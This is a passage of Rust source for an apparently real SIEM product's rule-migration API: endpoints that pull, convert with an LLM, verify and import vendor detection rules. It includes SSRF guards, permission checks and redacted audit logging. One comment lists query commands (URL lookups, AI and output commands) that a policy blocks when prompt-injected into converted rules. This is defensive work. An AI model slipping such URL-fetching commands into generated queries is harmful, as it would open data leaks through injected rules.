// SPDX-License-Identifier: AGPL-3.0-or-later

//! SIEM Migration Hub HTTP handlers.
//!
//! | Method | Path                           | Permission                                   |
//! |--------|--------------------------------|----------------------------------------------|
//! | GET    | `/api/siem-migration/vendors`  | `detections:view`                            |
//! | POST   | `/api/siem-migration/pull`     | `detections:create` (+ `settings:system` for a private address) |
//! | POST   | `/api/siem-migration/convert`  | `detections:create`                          |
//! | POST   | `/api/siem-migration/import`   | `detections:create` (+ `detections:promote` if activating) |
//! | GET    | `/api/siem-migration/sessions` | `detections:view`                            |

use std::collections::{BTreeMap, BTreeSet};

use axum::{
    extract::{Query, State},
    Extension, Json,
};
use nanosiem_core::audit::{AuditEvent, AuditSource, ClientContext, RULE_CREATED};
use nanosiem_core::auth::permissions;
use nanosiem_core::models::detection_rule::{
    DetectionMode, NewDetectionRule, RuleMode, Severity,
};
use nano_migrate::proof_engine::{
    convert_and_prove_rule, run_gate1_compile_check, AlertPreview, CegisRoundTrace,
    ConvertedRuleOutcome, Gate1CompileProof, Gate2PositiveProof, Gate3NegativeProof,
    Gate4CegisSummary, RuleConversionLlm, RuleProofBundle, SyntheticFixtureCase,
    UnknownFieldDiagnostic,
};
use nano_migrate::pullers::{
    parse_pasted_rules, pull_vendor_rules_with_policy, LivePullRequest, PullCredentials, PullError,
    PullNetworkPolicy, VendorPullOptions, MAX_PULL_RULES,
};
use nano_migrate::skill::{
    current_skill, vendor_catalog, CanonicalLogSourceDef, MIGRATIONS_CHANNEL_ID,
};
use nano_migrate::{
    ConversionClassification, IngestMethod, MigrationSession, RuleFormat, StoredRuleConversion,
    VendorCatalogEntry, VendorKind, VendorRule,
};
use nanosiem_core::siem_migration::repository::{
    SaveConversionProofInput, SaveSyntheticFixtureInput, SiemMigrationRepoError,
    SiemMigrationRepository,
};
use nanosiem_core::source_onboarding::repository::SourceOnboardingRepository;
use serde::{Deserialize, Serialize};
use utoipa::{IntoParams, OpenApi, ToSchema};
use uuid::Uuid;

use super::detections::crud::classify_realtime_for_nano;
use super::AuditExt;
use crate::error::{ApiError, ErrorResponse};
use crate::middleware::{ensure_permission, AuthContext};
use crate::state::AppState;

/// HTTP body cap for `POST /api/siem-migration/pull` (5 MiB paste + JSON headroom).
pub const MIGRATION_PULL_BODY_LIMIT: usize = 6 * 1024 * 1024;

/// Maximum number of rules converted in a single `POST /api/siem-migration/convert` call.
const MAX_CONVERT_BATCH: usize = 100;

/// Maximum length of an analyst-edited `npl_override` on import (32 KiB).
const MAX_NPL_OVERRIDE_BYTES: usize = 32 * 1024;

/// Timeout per LLM rule conversion/repair turn (seconds).
#[cfg(feature = "enterprise")]
const MIGRATION_LLM_TIMEOUT_SECS: u64 = 45;

/// Total wall-clock cap for `POST /api/siem-migration/pull` (seconds).
const MIGRATION_PULL_TIMEOUT_SECS: u64 = 60;

/// Total wall-clock cap for `POST /api/siem-migration/convert` (seconds).
const MIGRATION_CONVERT_TIMEOUT_SECS: u64 = 120;

fn resolve_tenant_id(auth: &AuthContext) -> Result<String, ApiError> {
    match auth.explicit_tenant_id() {
        Some(t) if t == nanosiem_core::auth::INVALID_TENANT_SENTINEL => Err(ApiError::Forbidden(
            "Malformed or conflicting tenant role claim".to_string(),
        )),
        Some(t) if !t.trim().is_empty() => Ok(t),
        _ => Ok("default".to_string()),
    }
}

/// Reconcile requested detection-rule tags against the caller's tenant scope (matching
/// `detections::crud::reconcile_rule_tags_for_create_caller` 1:1) so `POST /api/siem-migration/import`
/// can never be used to forge cross-tenant `tenant:<other>` tags or bypass tenant pinning.
fn reconcile_rule_tags_for_create_caller(
    auth: &AuthContext,
    requested: Option<Vec<String>>,
) -> Result<Option<Vec<String>>, ApiError> {
    let caller_tenant = auth.explicit_tenant_id();
    let is_unscoped_system_admin =
        caller_tenant.is_none() && auth.has_permission(permissions::SETTINGS_SYSTEM);
    nanosiem_core::auth::reconcile_rule_tags_for_create(
        requested,
        caller_tenant.as_deref(),
        is_unscoped_system_admin,
    )
    .map_err(|e| ApiError::Forbidden(e.to_string()))
}

/// Enforce `ai_command_policy` on imported/overridden migration nPL (blocks prompt-injected or
/// analyst-overridden `| inputlookup url=...`, `| lookup https://...`, `| ai`, and `| output`).
fn check_migration_npl_ai_policy(query: &str, allowed_commands: &[String]) -> Result<(), String> {
    let parsed = nanosiem_core::parse_query(query).map_err(|e| format!("Invalid nPL query: {e}"))?;
    if let Err(refusal) =
        nanosiem_core::search::ai_command_policy::check_ai_query(&parsed, allowed_commands)
    {
        return Err(refusal.to_string());
    }
    Ok(())
}

/// Convert a vendor rule title into nano's canonical `snake_case` rule name
/// (`^[a-z0-9][a-z0-9_-]*$`, max 120 chars) so imported rules pass Rule Editor
/// validation on the very first save without manual renaming.
fn canonical_snake_case_rule_name(raw: &str, fallback_id: &str) -> String {
    let mut out = String::with_capacity(raw.len().min(120));
    let mut last_was_sep = true;
    for ch in raw.chars() {
        if ch.is_ascii_alphanumeric() {
            out.push(ch.to_ascii_lowercase());
            last_was_sep = false;
        } else if ch == '-' && !last_was_sep {
            out.push('-');
            last_was_sep = true;
        } else if !last_was_sep {
            out.push('_');
            last_was_sep = true;
        }
        if out.len() >= 120 {
            break;
        }
    }
    let trimmed = out.trim_matches(|c| c == '_' || c == '-').to_string();
    if !trimmed.is_empty() && trimmed.chars().next().is_some_and(|c| c.is_ascii_alphanumeric()) {
        return trimmed;
    }
    let fallback: String = fallback_id
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c.to_ascii_lowercase() } else { '_' })
        .collect();
    let fallback = fallback.trim_matches('_');
    if fallback.is_empty() {
        "migrated_detection_rule".to_string()
    } else {
        format!("migrated_{fallback}")
    }
}

/// Extract the first safe `https://` reference URL from vendor rule metadata
/// (e.g. Sigma `references: ["https://..."]`).
fn extract_reference_url(metadata: &serde_json::Value) -> Option<String> {
    let candidates = metadata.get("references").and_then(|v| v.as_array())?;
    for item in candidates {
        if let Some(url) = item.as_str().map(str::trim) {
            if (url.starts_with("https://") || url.starts_with("http://")) && url.len() <= 512 {
                return Some(url.to_string());
            }
        }
    }
    None
}

/// Returns `true` when synthetic fixtures persisted from the proof bundle remain verified
/// (`false` whenever `npl_override` modified the proven query).
#[inline]
fn fixture_verified_passed(has_npl_override: bool) -> bool {
    !has_npl_override
}

fn server_pull_policy(state: &AppState) -> PullNetworkPolicy {
    let is_hosted = state.config.deployment_mode != crate::config::DeploymentMode::SelfHosted
        || nano_migrate::pullers::is_hosted_enclave();
    PullNetworkPolicy::for_deployment(is_hosted)
}

/// The server's policy as it applies to this caller: a SIEM at an internal
/// address needs `settings:system` (NAN-6317).
fn pull_policy_for(auth: &AuthContext, server: PullNetworkPolicy) -> PullNetworkPolicy {
    if auth.has_permission(permissions::SETTINGS_SYSTEM) {
        server
    } else {
        server.public_addresses_only()
    }
}

/// The audit log's name for why a live pull failed.
fn pull_failure_reason(err: &PullError) -> &'static str {
    match err {
        PullError::InvalidRequest(_) => "invalid_request",
        PullError::PolicyDenied(_) => "policy_denied",
        PullError::SsrfBlocked(_) => "address_blocked",
        PullError::NameNotResolved(_)
        | PullError::AddressRefused {
            unresolved: true, ..
        } => "name_not_resolved",
        PullError::AddressRefused {
            admin_can_pull: true,
            ..
        } => "private_address_needs_admin",
        PullError::AddressRefused { .. } => "address_blocked",
        PullError::Upstream(_) => "vendor_request_failed",
        PullError::ResponseTooLarge(_) => "response_too_large",
        PullError::ParseError(_) => "unreadable_rules",
    }
}

fn map_pull_err(err: PullError) -> ApiError {
    match err {
        PullError::InvalidRequest(m) | PullError::ParseError(m) => ApiError::ValidationError(m),
        PullError::PolicyDenied(m) => ApiError::Forbidden(m),
        err @ PullError::AddressRefused {
            admin_can_pull: true,
            ..
        } => ApiError::Forbidden(err.to_string()),
        err @ PullError::AddressRefused { .. } => ApiError::BadRequest(err.to_string()),
        PullError::SsrfBlocked(m) | PullError::NameNotResolved(m) => ApiError::BadRequest(format!("Blocked by SSRF guard: {m}")),
        PullError::ResponseTooLarge(m) => ApiError::BadRequest(m),
        PullError::Upstream(m) => ApiError::BadRequest(m),
    }
}

fn map_repo_err(err: SiemMigrationRepoError) -> ApiError {
    match err {
        SiemMigrationRepoError::NotFound => {
            ApiError::NotFound("SIEM migration session or conversion not found".into())
        }
        SiemMigrationRepoError::Invalid(m) => ApiError::ValidationError(m),
        SiemMigrationRepoError::Database(e) => {
            tracing::error!(error = %e, "SIEM migration storage query failed");
            ApiError::InternalError("SIEM migration storage unavailable".into())
        }
    }
}

// ---------------------------------------------------------------------------
// Enterprise `state.melod` LLM adapter (zero changes to ai_gateway / state/melod.rs)
// ---------------------------------------------------------------------------

#[cfg(feature = "enterprise")]
struct MelodMigrationLlm {
    client: std::sync::Arc<dyn nanosiem_enterprise::melod::AiClient>,
    label: String,
}

#[cfg(feature = "enterprise")]
#[async_trait::async_trait]
impl RuleConversionLlm for MelodMigrationLlm {
    async fn complete(&self, system_prompt: &str, user_prompt: &str) -> Result<String, String> {
        use nanosiem_enterprise::melod::ai_gateway::with_usage_agent;
        use nanosiem_enterprise::melod::types::Message;

        let fut = with_usage_agent(
            Some("siem_migration".to_string()),
            self.client
                .invoke(vec![Message::user(user_prompt.to_string())], system_prompt),
        );
        match tokio::time::timeout(
            std::time::Duration::from_secs(MIGRATION_LLM_TIMEOUT_SECS),
            fut,
        )
        .await
        {
            Ok(Ok(text)) => Ok(text),
            Ok(Err(err)) => Err(err.to_string()),
            Err(_) => Err("AI provider request timed out".into()),
        }
    }

    fn label(&self) -> &str {
        &self.label
    }
}

async fn resolve_optional_llm(state: &AppState, use_ai: bool) -> Option<Box<dyn RuleConversionLlm>> {
    if !use_ai {
        return None;
    }
    #[cfg(feature = "enterprise")]
    {
        let registry = state.agent_config_registry.read().await.clone()?;
        let client = match registry
            .get_client(&nanosiem_enterprise::melod::AgentId::Detection)
            .await
        {
            Ok(c) => c,
            Err(_) => registry.default_client().await.ok()?,
        };
        Some(Box::new(MelodMigrationLlm {
            client,
            label: "melod".to_string(),
        }))
    }
    #[cfg(not(feature = "enterprise"))]
    {
        let _ = state;
        None
    }
}

async fn is_ai_available(state: &AppState) -> bool {
    #[cfg(feature = "enterprise")]
    {
        if state.melod_service.read().await.is_none() {
            return false;
        }
        let Some(registry) = state.agent_config_registry.read().await.clone() else {
            return false;
        };
        !registry.is_hosted_included_only()
            || nanosiem_enterprise::melod::AgentId::Detection.is_hosted_included()
    }
    #[cfg(not(feature = "enterprise"))]
    {
        let _ = state;
        false
    }
}

// ---------------------------------------------------------------------------
// Request / Response Wire Types
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ListMigrationVendorsResponse {
    pub skill_version: String,
    pub ocsf_version: String,
    pub content_channel: String,
    pub ai_available: bool,
    /// True on hosted enclaves / managed deployments where insecure TLS and
    /// RFC 1918 private-network pulls are strictly disabled.
    #[serde(default)]
    pub hosted_enclave: bool,
    /// Whether server policy permits opt-in `allowInsecureTls` for self-managed
    /// on-prem vendors (`splunk`, `elastic`, `wazuh`, `qradar`).
    #[serde(default)]
    pub allow_insecure_tls_permitted: bool,
    /// Whether server policy permits RFC 1918 / IPv6-ULA private-network pulls
    /// for self-managed on-prem vendors. The caller also needs `settings:system`.
    #[serde(default)]
    pub private_networks_permitted: bool,
    pub vendors: Vec<VendorCatalogEntry>,
}

#[derive(Clone, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct PullMigrationRulesRequest {
    /// Source SIEM vendor (`splunk`, `sentinel`, `chronicle`, `elastic`,
    /// `wazuh`, `datadog`, `sumo_logic`, `qradar`, `sigma`).
    pub vendor: VendorKind,
    /// `api_pull`, `manual_paste`, or `file_upload`.
    pub mode: IngestMethod,
    /// Optional human-friendly session name.
    #[serde(default)]
    pub session_name: Option<String>,
    /// Target vendor base URL (used for `api_pull`; validated via SSRF guard, never stored with secrets).
    #[serde(default)]
    pub endpoint_url: Option<String>,
    /// Ephemeral credentials for `api_pull` (zeroized in memory, never logged or persisted).
    #[serde(default)]
    pub credentials: PullCredentials,
    /// Vendor-specific scoping parameters (`subscriptionId`, `projectId`, `spaceId`, `app`, etc.).
    #[serde(default)]
    pub options: VendorPullOptions,
    /// Rule format for `manual_paste` / `file_upload` (`spl`, `kql`, `yaral`, `elastic_json`,
    /// `wazuh_xml`, `datadog_json`, `sumo_json`, `qradar_aql`, `sigma_yaml`).
    #[serde(default)]
    pub format: Option<RuleFormat>,
    /// Raw pasted or uploaded rules text (`manual_paste` / `file_upload`).
    #[serde(default)]
    pub content: Option<String>,
    /// Optional cap on rules fetched (1..=500, default 100).
    #[serde(default)]
    pub max_rules: Option<usize>,
    /// Optional X.509 CA certificate bundle in PEM format (<= 64 KiB) for
    /// trusting an internal corporate CA during `api_pull`. Never logged or persisted.
    #[serde(default)]
    pub ca_pem: Option<String>,
    /// Opt-in bypass of TLS certificate verification for self-managed/on-prem
    /// SIEMs (`splunk`, `elastic`, `wazuh`, `qradar`). Strictly refused on
    /// hosted enclaves and on cloud SaaS vendors.
    #[serde(default)]
    pub allow_insecure_tls: bool,
}

impl std::fmt::Debug for PullMigrationRulesRequest {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("PullMigrationRulesRequest")
            .field("vendor", &self.vendor)
            .field("mode", &self.mode)
            .field("session_name", &self.session_name)
            .field(
                "endpoint_url",
                &self
                    .endpoint_url
                    .as_deref()
                    .map(nanosiem_core::ai_provider_safety::redact_url_for_log),
            )
            .field("credentials", &self.credentials)
            .field("options", &self.options)
            .field("format", &self.format)
            .field(
                "content",
                &self.content.as_ref().map(|c| format!("<{} bytes>", c.len())),
            )
            .field("max_rules", &self.max_rules)
            .field(
                "ca_pem",
                &if self.ca_pem.as_deref().is_some_and(|s| !s.trim().is_empty()) {
                    "[REDACTED]"
                } else {
                    "<none>"
                },
            )
            .field("allow_insecure_tls", &self.allow_insecure_tls)
            .finish()
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct PulledRuleItem {
    pub conversion_id: Uuid,
    pub vendor_rule_id: String,
    pub name: String,
    pub description: Option<String>,
    pub severity: Option<String>,
    pub enabled: bool,
    pub format: RuleFormat,
    pub raw_rule: String,
    pub mitre_tactics: Vec<String>,
    pub mitre_techniques: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct PullMigrationRulesResponse {
    pub session_id: Uuid,
    pub session_name: String,
    pub vendor: VendorKind,
    pub ingest_method: IngestMethod,
    pub skill_version: String,
    pub redacted_endpoint: Option<String>,
    pub pulled_count: usize,
    pub truncated: bool,
    pub warnings: Vec<String>,
    pub rules: Vec<PulledRuleItem>,
}

#[derive(Debug, Clone, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct InlineRuleInput {
    #[serde(default)]
    pub vendor_rule_id: Option<String>,
    pub name: String,
    #[serde(default)]
    pub description: Option<String>,
    #[serde(default)]
    pub severity: Option<String>,
    #[serde(default)]
    pub format: Option<RuleFormat>,
    pub raw_rule: String,
    #[serde(default)]
    pub metadata: Option<serde_json::Value>,
    #[serde(default)]
    pub mitre_tactics: Vec<String>,
    #[serde(default)]
    pub mitre_techniques: Vec<String>,
}

#[derive(Debug, Clone, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ConvertMigrationRulesRequest {
    /// Existing session created via `POST /api/siem-migration/pull`.
    #[serde(default)]
    pub session_id: Option<Uuid>,
    /// Optional subset of `conversion_id`s in `session_id` to convert (omit to convert all pending/session rules).
    #[serde(default)]
    pub conversion_ids: Option<Vec<Uuid>>,
    /// One-shot inline conversion without a prior pull call.
    #[serde(default)]
    pub vendor: Option<VendorKind>,
    #[serde(default)]
    pub session_name: Option<String>,
    #[serde(default)]
    pub rules: Vec<InlineRuleInput>,
    /// Whether to use configured `state.melod` AI when available (default `true`).
    #[serde(default = "default_true")]
    pub use_ai: bool,
}

fn default_true() -> bool {
    true
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ConvertedRuleRecordResponse {
    pub conversion_id: Uuid,
    pub outcome: ConvertedRuleOutcome,
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ConvertMigrationSummary {
    pub total: usize,
    pub verified_exact: usize,
    pub adapted_with_notes: usize,
    pub needs_review: usize,
    pub required_ocsf_classes: Vec<u32>,
    pub required_log_sources: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ConvertMigrationRulesResponse {
    pub session_id: Uuid,
    pub skill_version: String,
    pub ai_used: bool,
    pub summary: ConvertMigrationSummary,
    pub conversions: Vec<ConvertedRuleRecordResponse>,
}

#[derive(Debug, Clone, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ImportRuleOverride {
    pub conversion_id: Uuid,
    /// Optional analyst-edited nPL (re-verified by Gate 1 before save).
    #[serde(default)]
    pub npl_override: Option<String>,
    #[serde(default)]
    pub title_override: Option<String>,
    #[serde(default)]
    pub severity_override: Option<String>,
}

#[derive(Debug, Clone, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ImportMigrationRulesRequest {
    pub session_id: Uuid,
    /// Specific conversions to import (omit to import all passing non-imported rules in the session).
    #[serde(default)]
    pub items: Vec<ImportRuleOverride>,
    /// Target `RuleMode` for imported detections (defaults to `staging`; non-staging requires `detections:promote`).
    #[serde(default)]
    pub mode: Option<RuleMode>,
    /// Optional folder for imported detection rules (e.g. `endpoint`, `identity`, `cloud`).
    #[serde(default)]
    pub folder: Option<String>,
    /// Extra tags attached to all imported rules (automatically includes `migrated` + vendor tag).
    #[serde(default)]
    pub tags: Vec<String>,
    /// Allow importing `needs_review` rules into `staging` when analyst explicitly opts in.
    #[serde(default)]
    pub allow_needs_review: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ImportedRuleEntry {
    pub conversion_id: Uuid,
    pub rule_id: Option<Uuid>,
    pub rule_name: String,
    pub status: String,
    pub fixtures_persisted: usize,
    pub linked_sources: Vec<String>,
    pub error: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ImportMigrationRulesResponse {
    pub session_id: Uuid,
    pub imported_count: usize,
    pub skipped_count: usize,
    pub linked_onboarding_sources: Vec<String>,
    pub results: Vec<ImportedRuleEntry>,
}

#[derive(Debug, Clone, Deserialize, IntoParams)]
#[serde(rename_all = "camelCase")]
pub struct ListMigrationSessionsQuery {
    #[serde(default)]
    pub limit: Option<i64>,
    #[serde(default)]
    pub session_id: Option<Uuid>,
    #[serde(default)]
    pub include_conversions: Option<bool>,
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct MigrationSessionWithConversions {
    pub session: MigrationSession,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub conversions: Option<Vec<StoredRuleConversion>>,
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ListMigrationSessionsResponse {
    pub skill_version: String,
    pub sessions: Vec<MigrationSessionWithConversions>,
}

// ---------------------------------------------------------------------------
// Handlers
// ---------------------------------------------------------------------------

/// List supported SIEM vendors, verified read-only API endpoints, auth modes,
/// paste formats, and active Detection Engineering Skill version.
#[utoipa::path(
    get,
    path = "/api/siem-migration/vendors",
    tag = "siem_migration",
    responses(
        (status = 200, description = "Supported SIEM vendors and skill metadata", body = ListMigrationVendorsResponse),
        (status = 403, description = "Missing permission: detections:view", body = ErrorResponse),
    ),
    security(("bearer_auth" = []), ("api_key" = []))
)]
pub async fn list_siem_migration_vendors(
    State(state): State<AppState>,
    Extension(auth): Extension<AuthContext>,
) -> Result<Json<ListMigrationVendorsResponse>, ApiError> {
    ensure_permission(&auth, permissions::DETECTIONS_VIEW)?;
    let skill = current_skill();
    let policy = server_pull_policy(&state);
    Ok(Json(ListMigrationVendorsResponse {
        skill_version: skill.version.clone(),
        ocsf_version: skill.ocsf_version.clone(),
        content_channel: MIGRATIONS_CHANNEL_ID.to_string(),
        ai_available: is_ai_available(&state).await,
        hosted_enclave: policy.is_hosted_enclave(),
        allow_insecure_tls_permitted: policy.allows_insecure_tls(),
        private_networks_permitted: policy.allows_private_networks(),
        vendors: vendor_catalog(),
    }))
}

/// Pull detection rules (read-only, rules-only) from a source SIEM REST API via
/// SSRF-pinned HTTPS, OR ingest pasted/uploaded rules in any of the 9 supported
/// vendor formats. Credentials and custom CA PEMs are never logged or persisted.
/// A SIEM at a private address also needs `settings:system`.
#[utoipa::path(
    post,
    path = "/api/siem-migration/pull",
    tag = "siem_migration",
    request_body = PullMigrationRulesRequest,
    responses(
        (status = 200, description = "Pulled or parsed vendor rules saved into a new migration session", body = PullMigrationRulesResponse),
        (status = 400, description = "Invalid request, SSRF block, or vendor API error", body = ErrorResponse),
        (status = 403, description = "Missing permission: detections:create; or the SIEM address does not resolve or is private (a private address also needs settings:system); or TLS/network policy denied", body = ErrorResponse),
    ),
    security(("bearer_auth" = []), ("api_key" = []))
)]
pub async fn pull_siem_migration_rules(
    State(state): State<AppState>,
    Extension(auth): Extension<AuthContext>,
    Extension(client): Extension<ClientContext>,
    Json(request): Json<PullMigrationRulesRequest>,
) -> Result<Json<PullMigrationRulesResponse>, ApiError> {
    ensure_permission(&auth, permissions::DETECTIONS_CREATE)?;
    let tenant_id = resolve_tenant_id(&auth)?;
    let skill = current_skill();
    let policy = pull_policy_for(&auth, server_pull_policy(&state));

    let has_custom_ca_used = request.mode == IngestMethod::ApiPull
        && request
            .ca_pem
            .as_deref()
            .is_some_and(|s| !s.trim().is_empty());
    let allow_insecure_tls_used =
        request.mode == IngestMethod::ApiPull && request.allow_insecure_tls;

    let pull_result = match request.mode {
        IngestMethod::ApiPull => {
            let redacted_target = request
                .endpoint_url
                .as_deref()
                .map(nanosiem_core::ai_provider_safety::redact_url_for_log);
            let live_req = LivePullRequest {
                vendor: request.vendor,
                endpoint_url: request.endpoint_url.clone(),
                credentials: request.credentials,
                options: request.options,
                max_rules: request.max_rules.unwrap_or(100).clamp(1, MAX_PULL_RULES),
                ca_pem: request.ca_pem,
                allow_insecure_tls: request.allow_insecure_tls,
            };
            let pulled = tokio::time::timeout(
                std::time::Duration::from_secs(MIGRATION_PULL_TIMEOUT_SECS),
                pull_vendor_rules_with_policy(&live_req, &policy),
            )
            .await;
            let failure = match &pulled {
                Ok(Ok(_)) => None,
                Ok(Err(err)) => Some(pull_failure_reason(err)),
                Err(_) => Some("timed_out"),
            };
            if let Some(reason) = failure {
                // NAN-6317: a live pull can reach the private network, so a failed one
                // leaves a trace too. Origin only, never credentials or the error text.
                state
                    .emit_audit_durable(
                        AuditEvent::builder(AuditSource::Detection, "siem_migration_pull_failed")
                            .actor(Some(auth.user_id()), None)
                            .api_key(auth.api_key_id, auth.api_key_name.clone())
                            .resource("siem_migration_session", None, None)
                            .client_context(&client)
                            .details(serde_json::json!({
                                "vendor": request.vendor.as_str(),
                                "redacted_endpoint": redacted_target,
                                "reason": reason,
                                "allow_insecure_tls": allow_insecure_tls_used,
                                "has_custom_ca": has_custom_ca_used,
                            }))
                            .build(),
                    )
                    .await;
            }
            pulled.map_err(|_| {
                ApiError::Timeout(format!(
                    "SIEM migration rule pull timed out after {MIGRATION_PULL_TIMEOUT_SECS} seconds"
                ))
            })?
            .map_err(|err| {
                if matches!(
                    err,
                    PullError::PolicyDenied(_)
                        | PullError::SsrfBlocked(_)
                        | PullError::NameNotResolved(_)
                        | PullError::AddressRefused { .. }
                ) {
                    tracing::warn!(
                        target: "nano_security_egress",
                        event_type = "siem_migration_pull_blocked",
                        vendor = request.vendor.as_str(),
                        redacted_endpoint = redacted_target.as_deref().unwrap_or("<vendor-default>"),
                        hosted_enclave = policy.is_hosted_enclave(),
                        allow_insecure_tls = allow_insecure_tls_used,
                        has_custom_ca = has_custom_ca_used,
                        error = %err,
                        "Blocked SIEM migration live pull"
                    );
                }
                map_pull_err(err)
            })?
        }
        IngestMethod::ManualPaste | IngestMethod::FileUpload => {
            let format = request.format.unwrap_or_else(|| request.vendor.default_format());
            let content = request
                .content
                .as_deref()
                .ok_or_else(|| ApiError::ValidationError("content is required for paste/upload".into()))?;
            parse_pasted_rules(format, content, request.session_name.as_deref())
                .map_err(map_pull_err)?
        }
    };

    let session_name = request
        .session_name
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(String::from)
        .unwrap_or_else(|| {
            format!(
                "{} Migration ({})",
                pull_result.vendor.display_name(),
                chrono::Utc::now().format("%Y-%m-%d %H:%M UTC")
            )
        });

    let repo = SiemMigrationRepository::new(state.pool.clone());
    let (session, stored_conversions) = repo
        .create_session_with_rules(
            &tenant_id,
            &session_name,
            pull_result.vendor,
            request.mode,
            pull_result.redacted_endpoint.as_deref(),
            &skill.version,
            Some(auth.user_id()),
            &pull_result.rules,
        )
        .await
        .map_err(map_repo_err)?;

    let rules = stored_conversions
        .into_iter()
        .zip(pull_result.rules.into_iter())
        .map(|(conv, r)| PulledRuleItem {
            conversion_id: conv.id,
            vendor_rule_id: r.vendor_rule_id,
            name: r.name,
            description: r.description,
            severity: r.severity,
            enabled: r.enabled,
            format: r.format,
            raw_rule: r.raw_rule,
            mitre_tactics: r.mitre_tactics,
            mitre_techniques: r.mitre_techniques,
        })
        .collect::<Vec<_>>();

    // Audit the read-only pull/paste session creation durably (ONLY redacted origin & boolean TLS/network flags, NEVER secrets or ca_pem).
    state
        .emit_audit_durable(
            AuditEvent::builder(AuditSource::Detection, "siem_migration_pulled")
                .actor(Some(auth.user_id()), None)
                .api_key(auth.api_key_id, auth.api_key_name.clone())
                .resource("siem_migration_session", Some(session.id), Some(session.name.clone()))
                .client_context(&client)
                .details(serde_json::json!({
                    "vendor": session.vendor.as_str(),
                    "ingest_method": session.ingest_method.as_str(),
                    "redacted_endpoint": session.source_endpoint_redacted,
                    "pulled_count": rules.len(),
                    "truncated": pull_result.truncated,
                    "allow_insecure_tls": allow_insecure_tls_used,
                    "has_custom_ca": has_custom_ca_used,
                    "used_private_network": pull_result.used_private_network,
                }))
                .build(),
        )
        .await;

    Ok(Json(PullMigrationRulesResponse {
        session_id: session.id,
        session_name: session.name,
        vendor: session.vendor,
        ingest_method: session.ingest_method,
        skill_version: session.skill_version,
        redacted_endpoint: session.source_endpoint_redacted,
        pulled_count: rules.len(),
        truncated: pull_result.truncated,
        warnings: pull_result.warnings,
        rules,
    }))
}

/// Convert pulled or inline vendor rules into OCSF 1.10 nPL and prove each rule
/// through the deterministic 4-Gate Synthetic Proof Engine (with up to 3-round
/// CEGIS auto-repair).
#[utoipa::path(
    post,
    path = "/api/siem-migration/convert",
    tag = "siem_migration",
    request_body = ConvertMigrationRulesRequest,
    responses(
        (status = 200, description = "Converted rules with complete 4-Gate Synthetic Proof Bundles", body = ConvertMigrationRulesResponse),
        (status = 400, description = "Invalid conversion request", body = ErrorResponse),
        (status = 403, description = "Missing permission: detections:create", body = ErrorResponse),
        (status = 404, description = "Migration session not found", body = ErrorResponse),
    ),
    security(("bearer_auth" = []), ("api_key" = []))
)]
pub async fn convert_siem_migration_rules(
    State(state): State<AppState>,
    Extension(auth): Extension<AuthContext>,
    Json(request): Json<ConvertMigrationRulesRequest>,
) -> Result<Json<ConvertMigrationRulesResponse>, ApiError> {
    ensure_permission(&auth, permissions::DETECTIONS_CREATE)?;
    let tenant_id = resolve_tenant_id(&auth)?;
    let skill = current_skill();
    let repo = SiemMigrationRepository::new(state.pool.clone());

    let (session_id, targets): (Uuid, Vec<(Uuid, VendorRule)>) = if let Some(sid) = request.session_id {
        let _session = repo.get_session(&tenant_id, sid).await.map_err(map_repo_err)?;
        let mut stored = repo
            .list_conversions_for_session(&tenant_id, sid)
            .await
            .map_err(map_repo_err)?;
        if let Some(ref filter_ids) = request.conversion_ids {
            let allow: BTreeSet<Uuid> = filter_ids.iter().copied().collect();
            stored.retain(|c| allow.contains(&c.id));
        }
        if stored.len() > MAX_CONVERT_BATCH {
            return Err(ApiError::ValidationError(format!(
                "Convert batch exceeds limit of {MAX_CONVERT_BATCH} rules; pass conversionIds to batch"
            )));
        }
        let pairs = stored
            .into_iter()
            .map(|c| {
                let vr = VendorRule {
                    vendor: c.vendor,
                    format: c.vendor.default_format(),
                    vendor_rule_id: c.vendor_rule_id,
                    name: c.vendor_rule_name,
                    description: c.converted_description,
                    severity: c.converted_severity,
                    enabled: true,
                    raw_rule: c.vendor_rule_raw,
                    metadata: c.vendor_metadata,
                    mitre_tactics: c.converted_mitre_tactics,
                    mitre_techniques: c.converted_mitre_techniques,
                    tags: Vec::new(),
                };
                (c.id, vr)
            })
            .collect();
        (sid, pairs)
    } else {
        if request.rules.is_empty() {
            return Err(ApiError::ValidationError(
                "Provide either sessionId or a non-empty inline rules list".into(),
            ));
        }
        if request.rules.len() > MAX_CONVERT_BATCH {
            return Err(ApiError::ValidationError(format!(
                "Inline convert batch exceeds limit of {MAX_CONVERT_BATCH} rules"
            )));
        }
        let vendor = request.vendor.unwrap_or(VendorKind::Sigma);
        let vendor_rules: Vec<VendorRule> = request
            .rules
            .into_iter()
            .enumerate()
            .map(|(i, r)| VendorRule {
                vendor,
                format: r.format.unwrap_or_else(|| vendor.default_format()),
                vendor_rule_id: r
                    .vendor_rule_id
